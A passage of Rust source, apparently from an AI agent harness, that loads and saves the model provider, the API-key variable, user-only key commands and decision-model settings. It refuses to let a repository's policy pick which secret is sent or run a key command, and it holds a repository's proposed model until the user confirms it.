//! The harness's model choice and its first-run setup card.
//!
//! The repository's `.govrun/policy.toml` may name the `provider` and the
//! `model` under `[model]`. The name of the environment variable that
//! holds the key (`key_env`) lives only in the user's own GovRun config
//! (`[model] key_env`), never in a repository: a cloned repo must not pick
//! which secret GovRun sends. Keys themselves are never written anywhere.
//! The same holds for `[model] key_command`, the command that prints the
//! key: honoured from the user's config only, never from a repository.
//! When no model can run (no key in the environment, no choice) the pane
//! shows the setup card in place of the welcome block.

use std::path::{Path, PathBuf};
use std::time::Duration;

use crossterm::event::{KeyCode, KeyEvent, KeyEventKind, KeyModifiers};
use govrun_provider::{Catalog, ProviderKind};

/// The policy file, relative to the workspace.
pub const POLICY_FILE: &str = ".govrun/policy.toml";
/// The keys of `[model]` this module owns.
pub const CHOICE_KEYS: [&str; 4] = ["provider", "model", "key_env", "key_command"];
/// The decision model slot's table, `[decision] model = "jev-latest"`:
/// a model that answers typed questions beside the LLM, never instead of
/// it (see [`Choice::decision`]).
pub const DECISION_SECTION: &str = govrun_core::Config::DECISION_SECTION;
/// What a start with a decision model and no usable LLM says: the LLM
/// slot is the one that generates work.
pub const DECISION_NEEDS_LLM: &str =
    "a decision model answers yes/no and choices; pick an LLM with /model to generate work";
/// The one muted line when the offline profile turns the slot off.
pub const DECISION_OFFLINE: &str = "decision model off: offline profile";
/// Where a local Ollama listens.
pub const OLLAMA_ADDR: &str = "127.0.0.1:11434";
/// How a provider this build cannot run is marked.
pub const NOT_IN_BUILD: &str = "not in this build";
/// Why Bedrock rows are disabled in a build without the feature.
pub const BEDROCK_NOT_BUILT: &str = "not in this build · build with --features bedrock";
/// Why Bedrock rows are disabled without an AWS signal.
pub const AWS_NO_CREDENTIALS: &str = "aws: no credentials found · export AWS_PROFILE or AWS_ACCESS_KEY_ID, or sign in with aws sso login";

/// A provider the card offers.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Provider {
    Anthropic,
    OpenAi,
    Ollama,
    /// Amazon Bedrock: chosen by a Bedrock model id (`/model`), not cycled on
    /// the card, which asks for one key variable Bedrock does not use.
    Bedrock,
}

impl Provider {
    pub const ALL: [Provider; 3] = [Provider::Anthropic, Provider::OpenAi, Provider::Ollama];

    /// The word written to `[model] provider`.
    pub fn key(self) -> &'static str {
        match self {
            Provider::Anthropic => "anthropic",
            Provider::OpenAi => "openai",
            Provider::Ollama => "ollama",
            Provider::Bedrock => "bedrock",
        }
    }

    /// The name the card shows.
    pub fn label(self) -> &'static str {
        match self {
            Provider::Anthropic => "Anthropic",
            Provider::OpenAi => "OpenAI-compatible",
            Provider::Ollama => "Ollama",
            Provider::Bedrock => "Amazon Bedrock",
        }
    }

    /// True when this build has the provider: Anthropic, OpenAI (and
    /// compatible endpoints) and a local Ollama all run; Bedrock only in a
    /// build with the cargo feature `bedrock`.
    pub fn runnable(self) -> bool {
        self.kind().runs_in_this_build()
    }

    pub fn parse(s: &str) -> Option<Provider> {
        match s.trim().to_ascii_lowercase().as_str() {
            "anthropic" => Some(Provider::Anthropic),
            "openai" | "openai-compatible" => Some(Provider::OpenAi),
            "ollama" => Some(Provider::Ollama),
            "bedrock" => Some(Provider::Bedrock),
            _ => None,
        }
    }

    /// The environment variable read by default (none for Ollama, none
    /// for Bedrock, which signs with the AWS credential chain).
    pub fn default_key_env(self) -> &'static str {
        match self {
            Provider::Anthropic => "ANTHROPIC_API_KEY",
            Provider::OpenAi => "OPENAI_API_KEY",
            Provider::Ollama | Provider::Bedrock => "",
        }
    }

    fn kind(self) -> ProviderKind {
        match self {
            Provider::Anthropic => ProviderKind::Anthropic,
            Provider::OpenAi => ProviderKind::Openai,
            Provider::Ollama => ProviderKind::Ollama,
            Provider::Bedrock => ProviderKind::Bedrock,
        }
    }

    /// The provider serving a model id.
    pub fn of_model(id: &str) -> Provider {
        let kind = Catalog::bundled()
            .get(id)
            .map(|m| m.api)
            .unwrap_or_else(|| ProviderKind::infer(id));
        match kind {
            ProviderKind::Anthropic => Provider::Anthropic,
            ProviderKind::Openai | ProviderKind::Google => Provider::OpenAi,
            ProviderKind::Ollama => Provider::Ollama,
            ProviderKind::Bedrock => Provider::Bedrock,
        }
    }
}

/// True for a variable name GovRun may read a key from:
/// `^[A-Z_][A-Z0-9_]*$` ending in `_KEY` (so `_API_KEY` too): the same
/// rule as the names a key may be pasted under
/// ([`govrun_core::session_keys::valid_name`]).
pub fn valid_key_env(v: &str) -> bool {
    govrun_core::session_keys::valid_name(v)
}

/// The model choice: provider and model from the repository's policy,
/// the key variable from the user's config.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Choice {
    pub provider: Option<String>,
    pub model: Option<String>,
    /// From the user config only, and only when [`valid_key_env`].
    pub key_env: Option<String>,
    /// `[model] key_command = "…"` from the user config only: the command
    /// that prints the current provider's key.
    pub key_command: Option<String>,
    /// `[model.key_command] anthropic = "…"`: one command per provider
    /// (user config only).
    pub key_commands: std::collections::BTreeMap<String, String>,
    /// `[decision] model`: the decision model beside the LLM (the
    /// `[[decision]]` catalog table, never the LLM table), the
    /// repository's policy first, then the user's config.
    pub decision: Option<String>,
    /// `decision` came from the repository's policy, not the user's
    /// config: no call is made until the user confirms it once for this
    /// repository (`/decide confirm`).
    pub decision_from_repo: bool,
    /// `[decision] key_env` from the user config only: the variable the
    /// decision model's key is read from instead of its catalog default.
    pub decision_key_env: Option<String>,
    /// The provider the repository's policy names, held back until the
    /// user confirms it for this repository (`/model confirm`); until
    /// then [`Choice::provider`] is unset and the user's own model runs.
    pub proposed_provider: Option<String>,
    /// The model the repository's policy names, held back the same way.
    pub proposed_model: Option<String>,
    /// Things the card shows as warning rows (an ignored `key_env`).
    pub warnings: Vec<String>,
    /// The policy or the user config could not be read or parsed.
    pub error: Option<String>,
}

/// A `[decision]` string key of a parsed file.
fn decision_key(t: &toml::Table, k: &str) -> Option<String> {
    t.get(DECISION_SECTION)
        .and_then(|m| m.get(k))
        .and_then(|v| v.as_str())
        .map(|s| s.trim().to_string())
        .filter(|s| !s.is_empty())
}

/// The note for a `key_command` set while the provider is Amazon Bedrock.
pub const KEY_COMMAND_BEDROCK: &str =
    "key_command is not used for Amazon Bedrock: it signs with your AWS credentials";

/// A `[model]` string key of a parsed file.
fn model_key(t: &toml::Table, k: &str) -> Option<String> {
    t.get("model")
        .and_then(|m| m.get(k))
        .and_then(|v| v.as_str())
        .map(|s| s.trim().to_string())
        .filter(|s| !s.is_empty())
}

/// A file's text: `Ok(None)` when it does not exist; any other read
/// failure (a non-UTF-8 file included) is an error.
pub fn read_optional(path: &Path) -> Result<Option<String>, String> {
    match std::fs::read_to_string(path) {
        Ok(t) => Ok(Some(t)),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(None),
        Err(e) => Err(format!("{}: {e}", path.display())),
    }
}

impl Choice {
    /// The choice from the policy's and the user config's texts.
    pub fn from_parts(policy: Option<&str>, user: Option<&str>) -> Choice {
        let mut c = Choice::default();
        if let Some(text) = policy {
            match text.parse::<toml::Table>() {
                Ok(t) => {
                    c.provider = model_key(&t, "provider");
                    c.model = model_key(&t, "model");
                    if let Some(k) = model_key(&t, "key_env") {
                        c.warnings.push(format!(
                            "key_env = \"{}\" in {POLICY_FILE} ignored: a repository cannot pick the key variable",
                            govrun_tui::sanitize(&k)
                        ));
                    }
                    if t.get("model").and_then(|m| m.get("key_command")).is_some() {
                        c.warnings.push(format!(
                            "key_command in {POLICY_FILE} ignored: a repository cannot run a command for the key"
                        ));
                    }
                    c.decision = decision_key(&t, "model");
                    c.decision_from_repo = c.decision.is_some();
                    if let Some(k) = decision_key(&t, "key_env") {
                        c.warnings.push(format!(
                            "[decision] key_env = \"{}\" in {POLICY_FILE} ignored: a repository cannot pick the key variable",
                            govrun_tui::sanitize(&k)
                        ));
                    }
                }
                Err(e) => c.error = Some(format!("{POLICY_FILE}: {}", one_line(&e.to_string()))),
            }
        }
        if let Some(text) = user {
            match text.parse::<toml::Table>() {
                Ok(t) => {
                    // The repository's choice wins, as for `[model]`.
                    if c.decision.is_none() {
                        c.decision = decision_key(&t, "model");
                    }
                    if let Some(k) = decision_key(&t, "key_env") {
                        if valid_key_env(&k) {
                            c.decision_key_env = Some(k);
                        } else {
                            c.warnings.push(format!(
                                "[decision] key_env = \"{}\" in your config ignored: use a name like MY_API_KEY",
                                govrun_tui::sanitize(&k)
                            ));
                        }
                    }
                    if let Some(k) = model_key(&t, "key_env") {
                        if valid_key_env(&k) {
                            c.key_env = Some(k);
                        } else {
                            c.warnings.push(format!(
                                "key_env = \"{}\" in your config ignored: use a name like MY_API_KEY",
                                govrun_tui::sanitize(&k)
                            ));
                        }
                    }
                    match t.get("model").and_then(|m| m.get("key_command")) {
                        Some(toml::Value::String(cmd)) if !cmd.trim().is_empty() => {
                            c.key_command = Some(cmd.trim().to_string());
                        }
                        Some(toml::Value::Table(per)) => {
                            for (name, v) in per {
                                match v.as_str().map(str::trim).filter(|v| !v.is_empty()) {
                                    Some(cmd) => {
                                        c.key_commands
                                            .insert(name.trim().to_ascii_lowercase(), cmd.to_string());
                                    }
                                    None => c.warnings.push(format!(
                                        "key_command for {} in your config ignored: it is not a command",
                                        govrun_tui::sanitize(name)
                                    )),
                                }
                            }
                        }
                        Some(_) => c.warnings.push(
                            "key_command in your config ignored: it is not a command".to_string(),
                        ),
                        None => {}
                    }
                }
                Err(e) => {
                    c.error.get_or_insert(format!(
                        "your {} config: {}",
                        govrun_tui::PRODUCT,
                        one_line(&e.to_string())
                    ));
                }
            }
        }
        c
    }

    /// The choice in the workspace's policy and the user's config.
    pub fn load(workspace: &Path) -> Choice {
        Choice::load_from(&workspace.join(POLICY_FILE), user_config_path().as_deref())
    }

    /// [`Choice::load`] from explicit files.
    pub fn load_from(policy: &Path, user: Option<&Path>) -> Choice {
        if let Some(u) = user {
            prune_dead_confirmed(u);
        }
        let p = read_optional(policy);
        let u = user.map(read_optional).unwrap_or(Ok(None));
        let u_text = u.as_ref().ok().and_then(Clone::clone);
        let mut c = Choice::from_parts(
            p.as_ref().ok().and_then(|t| t.as_deref()),
            u.as_ref().ok().and_then(|t| t.as_deref()),
        );
        if let Some(ws) = policy.parent().and_then(Path::parent) {
            let user_text = u_text.as_deref();
            c.hold_unconfirmed(ws, user_text);
        }
        if let Err(e) = p.and(u) {
            c.error = Some(e);
        }
        c
    }

    /// The repository's provider and model are a proposal: unless the
    /// user confirmed this exact pair for `workspace` (user config
    /// `[model] confirmed`), they move to `proposed_*` and the user's own
    /// model runs.
    fn hold_unconfirmed(&mut self, workspace: &Path, user: Option<&str>) {
        if self.provider.is_none() && self.model.is_none() {
            return;
        }
        let key = repo_model_key(workspace, self.provider.as_deref(), self.model.as_deref());
        if user.is_some_and(|u| govrun_core::config::repo_model_confirmed_from(u, &key)) {
            return;
        }
        self.proposed_provider = self.provider.take();
        self.proposed_model = self.model.take();
    }

    /// The key `/model confirm` saves for the held-back proposal.
    pub fn proposal_key(&self, workspace: &Path) -> Option<String> {
        self.has_proposal().then(|| {
            repo_model_key(
                workspace,
                self.proposed_provider.as_deref(),
                self.proposed_model.as_deref(),
            )
        })
    }

    /// Whether the repository names a model or provider the user has not
    /// confirmed.
    pub fn has_proposal(&self) -> bool {
        self.proposed_provider.is_some() || self.proposed_model.is_some()
    }

    /// What the proposal names, for a line: the model, else the provider.
    pub fn proposal_name(&self) -> Option<String> {
        self.proposed_model
            .as_deref()
            .or(self.proposed_provider.as_deref())
            .map(govrun_tui::sanitize)
    }

    /// The welcome-card line for an unconfirmed proposal.
    pub fn proposal_line(&self) -> Option<String> {
        self.proposal_name()
            .map(|n| format!("repository proposes {n} · /model confirm"))
    }

    pub fn is_empty(&self) -> bool {
        self.provider.is_none() && self.model.is_none()
    }

    /// The variable holding the key: the user's `key_env`, else the
    /// provider's default.
    pub fn key_var(&self) -> Option<String> {
        self.key_env.clone().or_else(|| {
            let p = self
                .provider
                .as_deref()
                .and_then(Provider::parse)
                .or_else(|| self.model.as_deref().map(Provider::of_model))
                .unwrap_or(Provider::Anthropic);
            Some(p.default_key_env().to_string()).filter(|v| !v.is_empty())
        })
    }

    /// The provider in use: the configured one, else the model's, else
    /// Anthropic.
    fn current_provider(&self) -> Provider {
        self.provider
            .as_deref()
            .and_then(Provider::parse)
            .or_else(|| self.model.as_deref().map(Provider::of_model))
            .unwrap_or(Provider::Anthropic)
    }

    /// The variable a provider named in `[model.key_command]` reads its
    /// key from: Anthropic's and OpenAI's as the provider factory reads
    /// them (the user's `key_env` where it applies), a catalog vendor's
    /// own (`DEEPSEEK_API_KEY`). `None` for Bedrock, Ollama and a name
    /// that has no key variable.
    pub fn key_var_of(&self, provider: &str) -> Option<String> {
        let chosen = self.key_env.clone().filter(|v| !v.trim().is_empty());
        match provider {
            "anthropic" => Some(chosen.unwrap_or_else(|| "ANTHROPIC_API_KEY".to_string())),
            "openai" => Some(
                chosen
                    .filter(|_| {
                        self.provider
                            .as_deref()
                            .is_some_and(|p| p.starts_with("openai"))
                    })
                    .unwrap_or_else(|| "OPENAI_API_KEY".to_string()),
            ),
            "bedrock" | "ollama" => None,
            other => govrun_provider::vendor(other)
                .and_then(|v| v.key_env)
                .map(str::to_string),
        }
    }

    /// Each `(key variable, command)` the user's `key_command` names: the
    /// plain string for the user's own `key_env`, else `ANTHROPIC_API_KEY`
    /// (never a variable the repository's provider or model picks: a
    /// cloned repo must not steer the user's key to another vendor), then
    /// the per-provider table, where the user names each provider.
    pub fn key_commands_by_var(&self) -> Vec<(String, String)> {
        let mut out: Vec<(String, String)> = Vec::new();
        if let Some(cmd) = &self.key_command {
            let var = self
                .key_env
                .clone()
                .filter(|v| !v.trim().is_empty())
                .unwrap_or_else(|| "ANTHROPIC_API_KEY".to_string());
            if valid_key_env(&var) {
                out.push((var, cmd.clone()));
            }
        }
        for (name, cmd) in &self.key_commands {
            if let Some(v) = self.key_var_of(name).filter(|v| valid_key_env(v))
                && !out.iter().any(|(k, _)| *k == v)
            {
                out.push((v, cmd.clone()));
            }
        }
        out
    }

    /// Muted notes for `key_command` entries that are not used: one for
    /// Amazon Bedrock, one per table name with no key variable.
    pub fn key_command_notes(&self) -> Vec<String> {
        let mut out = Vec::new();
        let plain_on_bedrock =
            self.key_command.is_some() && self.current_provider() == Provider::Bedrock;
        if plain_on_bedrock || self.key_commands.contains_key("bedrock") {
            out.push(KEY_COMMAND_BEDROCK.to_string());
        }
        for name in self.key_commands.keys() {
            if name != "bedrock" && self.key_var_of(name).is_none() {
                out.push(format!(
                    "key_command for {} not used: it has no key variable",
                    govrun_tui::sanitize(name)
                ));
            }
        }
        out
    }

    /// Registers each [`Choice::key_commands_by_var`] with the session key
    /// store: run at most once in this process, the first time a provider
    /// needs that key and neither the environment nor a paste has it.
    pub fn register_key_commands(&self) {
        for (var, cmd) in self.key_commands_by_var() {
            govrun_core::session_keys::set_command(&var, &cmd);
        }
    }
}

fn one_line(s: &str) -> String {
    s.split_whitespace().collect::<Vec<_>>().join(" ")
}

/// The user's GovRun config file.
pub fn user_config_path() -> Option<PathBuf> {
    govrun_core::Config::path()
}

/// Policy text with this module's `[model]` keys removed, so the policy
/// parser (which knows only `window` and `soft_cap_pct`) accepts it.
pub fn strip_choice(text: &str) -> String {
    let Ok(mut table) = text.parse::<toml::Table>() else {
        return text.to_string();
    };
    // `[decision] model` and `key_env` are the harness's own; anything
    // else in the table (`delegate = false`, or what a repository may not
    // set) goes on to the policy parser, which judges it.
    let mut changed = false;
    if let Some(d) = table
        .get_mut(DECISION_SECTION)
        .and_then(|m| m.as_table_mut())
    {
        changed |= d.remove("model").is_some();
        changed |= d.remove("key_env").is_some();
        if d.is_empty() {
            table.remove(DECISION_SECTION);
        }
    }
    if let Some(model) = table.get_mut("model").and_then(|m| m.as_table_mut())
        && CHOICE_KEYS.iter().any(|k| model.contains_key(*k))
    {
        for k in CHOICE_KEYS {
            model.remove(k);
        }
        changed = true;
    }
    if !changed {
        return text.to_string();
    }
    toml::to_string(&table).unwrap_or_else(|_| text.to_string())
}

/// `text` with `[section] key = value` for each pair, edited in place:
/// comments, order and every other key are kept; a table written as
/// `[model] # note`, with dotted keys or inline is found, never
/// duplicated. Text that does not parse is an error and nothing is
/// written.
pub fn set_keys(text: &str, section: &str, pairs: &[(&str, &str)]) -> Result<String, String> {
    let mut doc = text
        .parse::<toml_edit::DocumentMut>()
        .map_err(|e| one_line(&e.to_string()))?;
    if !doc.contains_key(section) {
        doc.insert(section, toml_edit::Item::Table(toml_edit::Table::new()));
    }
    let item = &mut doc[section];
    if let Some(t) = item.as_table_like_mut() {
        for (k, v) in pairs {
            t.insert(k, toml_edit::value(*v));
        }
    } else {
        return Err(format!("`{section}` is not a table"));
    }
    Ok(doc.to_string())
}

/// Writes `contents` to `path` atomically (see
/// [`govrun_core::fsutil::write_atomic`]): owner-only when new.
pub use govrun_core::fsutil::write_atomic;

/// Sets `[section] key = value` pairs in the TOML file at `path`: a
/// missing file starts from `fallback`, an unreadable or unparsable one
/// is refused.
pub fn update_toml_file(
    path: &Path,
    fallback: &str,
    section: &str,
    pairs: &[(&str, &str)],
) -> Result<(), String> {
    let text = read_optional(path)?.unwrap_or_else(|| fallback.to_string());
    let out = set_keys(&text, section, pairs).map_err(|e| format!("{}: {e}", path.display()))?;
    write_atomic(path, &out).map_err(|e| format!("{}: {e}", path.display()))
}

/// `[context]` in the user config at `path`: `auto_compact` and/or
/// `soft_cap_pct`, edited in place (comments and other keys kept). A
/// missing file is created; an unparsable one is refused.
pub fn update_context_file(
    path: &Path,
    auto_compact: Option<bool>,
    soft_cap_pct: Option<u8>,
) -> Result<(), String> {
    let text = read_optional(path)?.unwrap_or_default();
    let fail = |e: String| format!("{}: {e}", path.display());
    let mut doc = text
        .parse::<toml_edit::DocumentMut>()
        .map_err(|e| fail(one_line(&e.to_string())))?;
    if !doc.contains_key("context") {
        doc.insert("context", toml_edit::Item::Table(toml_edit::Table::new()));
    }
    let t = doc["context"]
        .as_table_like_mut()
        .ok_or_else(|| fail("`context` is not a table".to_string()))?;
    if let Some(on) = auto_compact {
        t.insert("auto_compact", toml_edit::value(on));
    }
    if let Some(p) = soft_cap_pct {
        t.insert("soft_cap_pct", toml_edit::value(i64::from(p)));
    }
    write_atomic(path, &doc.to_string()).map_err(|e| fail(e.to_string()))
}

/// Where the card saves.
#[derive(Debug, Clone)]
pub struct Places {
    /// The repository's policy file.
    pub policy: PathBuf,
    /// The user's GovRun config (for `key_env`).
    pub user: Option<PathBuf>,
}

impl Places {
    pub fn of(workspace: &Path) -> Places {
        Places {
            policy: workspace.join(POLICY_FILE),
            user: user_config_path(),
        }
    }
}

/// Saves the choice: provider and model to the repository's policy (a
/// new one from the default policy text), the key variable to the user's
/// config, unless it is the provider's default.
pub fn save_choice(
    places: &Places,
    provider: Provider,
    model: &str,
    key_env: &str,
) -> Result<(), String> {
    update_toml_file(
        &places.policy,
        &govrun_govern::Policy::default_text(govrun_tui::PRODUCT),
        "model",
        &[("provider", provider.key()), ("model", model)],
    )?;
    if !key_env.is_empty() {
        let Some(user) = &places.user else {
            return Err(format!(
                "could not determine the {} config directory",
                govrun_tui::PRODUCT
            ));
        };
        update_toml_file(user, "", "model", &[("key_env", key_env)])?;
    }
    // The user's own pick: confirmed for this repository, no proposal.
    if let Some(ws) = places.policy.parent().and_then(Path::parent) {
        let key = repo_model_key(ws, Some(provider.key()), Some(model));
        let _ = save_repo_model_confirmed(places, &key);
    }
    Ok(())
}

/// Drops `[model] confirmed` entries whose workspace folder is gone (a
/// test's or an eval's temp folder) and writes the file back once. A
/// file that does not read or parse is left alone.
pub fn prune_dead_confirmed(path: &Path) {
    let Ok(Some(text)) = read_optional(path) else {
        return;
    };
    let Ok(mut doc) = text.parse::<toml_edit::DocumentMut>() else {
        return;
    };
    let Some(list) = doc
        .get_mut("model")
        .and_then(|m| m.as_table_like_mut())
        .and_then(|m| m.get_mut("confirmed"))
        .and_then(|c| c.as_array_mut())
    else {
        return;
    };
    let before = list.len();
    list.retain(|v| {
        v.as_str().is_none_or(|k| {
            let ws = k.rsplit_once('#').map_or(k, |(w, _)| w);
            Path::new(ws).exists()
        })
    });
    if list.len() != before {
        let _ = write_atomic(path, &doc.to_string());
    }
}

/// The key a repository's confirmed model choice is saved under (user
/// config `[model] confirmed`): the workspace and a digest of the
/// provider and model it names, so a changed choice needs a new confirm.
pub fn repo_model_key(workspace: &Path, provider: Option<&str>, model: Option<&str>) -> String {
    govrun_core::config::repo_confirm_key(
        workspace,
        &format!(
            "model:{}/{}",
            provider.unwrap_or_default(),
            model.unwrap_or_default()
        ),
    )
}

/// Records in the user config (`[model] confirmed`) that the user
/// confirmed the model a repository's policy names; `key` is
/// [`Choice::proposal_key`].
pub fn save_repo_model_confirmed(places: &Places, key: &str) -> Result<(), String> {
    let Some(path) = places.user.clone() else {
        return Err(format!(
            "could not determine the {} config directory",
            govrun_tui::PRODUCT
        ));
    };
    let text = read_optional(&path)?.unwrap_or_default();
    let mut doc = text
        .parse::<toml_edit::DocumentMut>()
        .map_err(|e| format!("{}: {}", path.display(), one_line(&e.to_string())))?;
    let section = doc
        .entry("model")
        .or_insert(toml_edit::Item::Table(toml_edit::Table::new()))
        .as_table_mut()
        .ok_or_else(|| format!("{}: [model] is not a table", path.display()))?;
    let list = section
        .entry("confirmed")
        .or_insert(toml_edit::value(toml_edit::Array::new()))
        .as_array_mut()
        .ok_or_else(|| format!("{}: [model] confirmed is not a list", path.display()))?;
    if !list.iter().any(|x| x.as_str() == Some(key)) {
        list.push(key);
    }
    write_atomic(&path, &doc.to_string()).map_err(|e| format!("{}: {e}", path.display()))
}

/// The decision model `id` from the `[[decision]]` table (with the user
/// config's overrides), never the LLM table: `gpt-6-luna` names an LLM
/// row and a decision row, and this is the decision one.
pub fn decision_row(id: &str) -> Option<govrun_provider::DecisionInfo> {
    Catalog::for_user().decision(id.trim()).cloned()
}

/// A decision model's short name (see [`govrun_core::decision_short`]).
pub fn decision_short(id: &str) -> String {
    govrun_core::decision_short(id)
}

/// `<llm> + <decision>` (`claude-haiku-4-5 + jev`), or the LLM alone.
pub fn model_pair(llm: &str, decision: Option<&str>) -> String {
    match decision.map(str::trim).filter(|d| !d.is_empty()) {
        Some(d) => format!("{llm} + {}", decision_short(d)),
        None => llm.to_string(),
    }
}

/// The variable a decision model's key is read from: the user's
/// `[decision] key_env`, else the catalog row's.
pub fn decision_key_var(info: &govrun_provider::DecisionInfo, choice: &Choice) -> String {
    choice
        .decision_key_env
        .clone()
        .unwrap_or_else(|| info.key_env.clone())
}

/// Saves the decision slot: `[decision] model = id` in the user's config,
/// or in the repository's policy with `to_policy` (the list's save pick,
/// as `[model]` is saved). `None` takes the key out of that file.
pub fn save_decision(places: &Places, id: Option<&str>, to_policy: bool) -> Result<(), String> {
    let (path, fallback) = if to_policy {
        (
            places.policy.clone(),
            govrun_govern::Policy::default_text(govrun_tui::PRODUCT),
        )
    } else {
        match &places.user {
            Some(u) => (u.clone(), String::new()),
            None => {
                return Err(format!(
                    "could not determine the {} config directory",
                    govrun_tui::PRODUCT
                ));
            }
        }
    };
    match id {
        Some(id) => update_toml_file(&path, &fallback, DECISION_SECTION, &[("model", id)]),
        None => {
            let Some(text) = read_optional(&path)? else {
                return Ok(());
            };
            let out = remove_key(&text, DECISION_SECTION, "model")
                .map_err(|e| format!("{}: {e}", path.display()))?;
            if out == text {
                return Ok(());
            }
            write_atomic(&path, &out).map_err(|e| format!("{}: {e}", path.display()))
        }
    }
}

/// The user's delegation for decision model `id` (user config
/// `[decision."<id>"]`: `delegate`, `min_confidence`, `exclude`), with a
/// warning for each value that cannot stand. A missing table is annotate.
pub fn read_delegation(user: Option<&str>, id: &str) -> (govrun_govern::Delegation, Vec<String>) {
    let mut d = govrun_govern::Delegation::default();
    let mut warnings = Vec::new();
    let Some(t) = user
        .and_then(|u| u.parse::<toml::Table>().ok())
        .and_then(|t| t.get(DECISION_SECTION).cloned())
        .and_then(|v| v.get(id).cloned())
    else {
        return (d, warnings);
    };
    let shown = govrun_tui::sanitize(id);
    match t.get("delegate") {
        None => {}
        Some(v) => match v.as_str().and_then(govrun_govern::DelegateLevel::parse) {
            Some(l) => d.level = l,
            None => warnings.push(format!(
                "[decision.\"{shown}\"] delegate ignored: use annotate, low or medium"
            )),
        },
    }
    if let Some(v) = t.get("min_confidence") {
        match v.as_float().or_else(|| v.as_integer().map(|i| i as f64)) {
            Some(c) => d.min_confidence = govrun_govern::decide::clamp_confidence(c as f32),
            None => warnings.push(format!(
                "[decision.\"{shown}\"] min_confidence ignored: use a number from 0.80 to 0.99"
            )),
        }
    }
    if let Some(v) = t.get("exclude") {
        match v.as_array() {
            Some(a) => {
                d.exclude = a
                    .iter()
                    .filter_map(|x| x.as_str())
                    .map(|x| x.trim().to_string())
                    .filter(|x| !x.is_empty())
                    .collect()
            }
            None => warnings.push(format!(
                "[decision.\"{shown}\"] exclude ignored: use a list of words"
            )),
        }
    }
    (d, warnings)
}

/// Saves the user's delegation for decision model `id` to the user config
/// (never the repository's policy): `[decision."<id>"] delegate`,
/// `min_confidence`, `exclude`.
pub fn save_delegation(
    places: &Places,
    id: &str,
    d: &govrun_govern::Delegation,
) -> Result<(), String> {
    let Some(path) = places.user.clone() else {
        return Err(format!(
            "could not determine the {} config directory",
            govrun_tui::PRODUCT
        ));
    };
    let text = read_optional(&path)?.unwrap_or_default();
    let mut doc = text
        .parse::<toml_edit::DocumentMut>()
        .map_err(|e| format!("{}: {}", path.display(), one_line(&e.to_string())))?;
    let section = doc
        .entry(DECISION_SECTION)
        .or_insert(toml_edit::Item::Table(toml_edit::Table::new()))
        .as_table_mut()
        .ok_or_else(|| format!("{}: [decision] is not a table", path.display()))?;
    let mut t = toml_edit::Table::new();
    t.insert("delegate", toml_edit::value(d.level.word()));
    let c = (f64::from(govrun_govern::decide::clamp_confidence(d.min_confidence)) * 100.0).round()
        / 100.0;
    t.insert("min_confidence", toml_edit::value(c));
    let mut a = toml_edit::Array::new();
    for e in &d.exclude {
        a.push(e.as_str());
    }
    t.insert("exclude", toml_edit::value(a));
    section.insert(id, toml_edit::Item::Table(t));
    write_atomic(&path, &doc.to_string()).map_err(|e| format!("{}: {e}", path.display()))
}

/// Whether the turn-end checkpoint is on: the user config's `[decision]
/// checkpoint`, on unless it is `false`. A repository cannot set it.
pub fn decision_checkpoint(user: Option<&str>) -> bool {
    user.and_then(|u| u.parse::<toml::Table>().ok())
        .and_then(|t| t.get(DECISION_SECTION).cloned())
        .and_then(|v| v.get("checkpoint").cloned())
        .and_then(|v| v.as_bool())
        .unwrap_or(true)
}

/// Whether the agent is offered the `decide` tool: the user config's
/// `[decision] tool`, on unless it is `false`. A repository cannot set it.
pub fn decision_tool(user: Option<&str>) -> bool {
    user.and_then(|u| u.parse::<toml::Table>().ok())
        .and_then(|t| t.get(DECISION_SECTION).cloned())
        .and_then(|v| v.get("tool").cloned())
        .and_then(|v| v.as_bool())
        .unwrap_or(true)
}

/// Whether review is on: the user config's `[decision] review`, off
/// unless it is `true`. A repository cannot set it.
pub fn decision_review(user: Option<&str>) -> bool {
    user.and_then(|u| u.parse::<toml::Table>().ok())
        .and_then(|t| t.get(DECISION_SECTION).cloned())
        .and_then(|v| v.get("review").cloned())
        .and_then(|v| v.as_bool())
        .unwrap_or(false)
}

/// Saves `[decision] review = on` in the user config (never the
/// repository's policy).
pub fn save_decision_review(places: &Places, on: bool) -> Result<(), String> {
    let Some(path) = places.user.clone() else {
        return Err(format!(
            "could not determine the {} config directory",
            govrun_tui::PRODUCT
        ));
    };
    let text = read_optional(&path)?.unwrap_or_default();
    let mut doc = text
        .parse::<toml_edit::DocumentMut>()
        .map_err(|e| format!("{}: {}", path.display(), one_line(&e.to_string())))?;
    let section = doc
        .entry(DECISION_SECTION)
        .or_insert(toml_edit::Item::Table(toml_edit::Table::new()))
        .as_table_mut()
        .ok_or_else(|| format!("{}: [decision] is not a table", path.display()))?;
    section.insert("review", toml_edit::value(on));
    write_atomic(&path, &doc.to_string()).map_err(|e| format!("{}: {e}", path.display()))
}

/// The key a repository's confirmed decision model is saved under: the
/// workspace's full path and the model id.
fn confirmed_key(workspace: &Path, id: &str) -> String {
    let ws = workspace
        .canonicalize()
        .unwrap_or_else(|_| workspace.to_path_buf());
    format!("{}#{id}", ws.display())
}

/// Whether the user confirmed decision model `id`, named by the policy of
/// `workspace`, for that repository (user config `[decision] confirmed`).
pub fn repo_decision_confirmed(user: Option<&str>, workspace: &Path, id: &str) -> bool {
    let want = confirmed_key(workspace, id);
    user.and_then(|u| u.parse::<toml::Table>().ok())
        .and_then(|t| t.get(DECISION_SECTION).cloned())
        .and_then(|v| v.get("confirmed").cloned())
        .and_then(|v| v.as_array().cloned())
        .is_some_and(|a| a.iter().any(|x| x.as_str() == Some(want.as_str())))
}

/// Records in the user config that the user confirmed decision model
/// `id` for the repository at `workspace`.
pub fn save_repo_decision_confirmed(
    places: &Places,
    workspace: &Path,
    id: &str,
) -> Result<(), String> {
    let Some(path) = places.user.clone() else {
        return Err(format!(
            "could not determine the {} config directory",
            govrun_tui::PRODUCT
        ));
    };
    let text = read_optional(&path)?.unwrap_or_default();
    let mut doc = text
        .parse::<toml_edit::DocumentMut>()
        .map_err(|e| format!("{}: {}", path.display(), one_line(&e.to_string())))?;
    let section = doc
        .entry(DECISION_SECTION)
        .or_insert(toml_edit::Item::Table(toml_edit::Table::new()))
        .as_table_mut()
        .ok_or_else(|| format!("{}: [decision] is not a table", path.display()))?;
    let key = confirmed_key(workspace, id);
    let list = section
        .entry("confirmed")
        .or_insert(toml_edit::value(toml_edit::Array::new()))
        .as_array_mut()
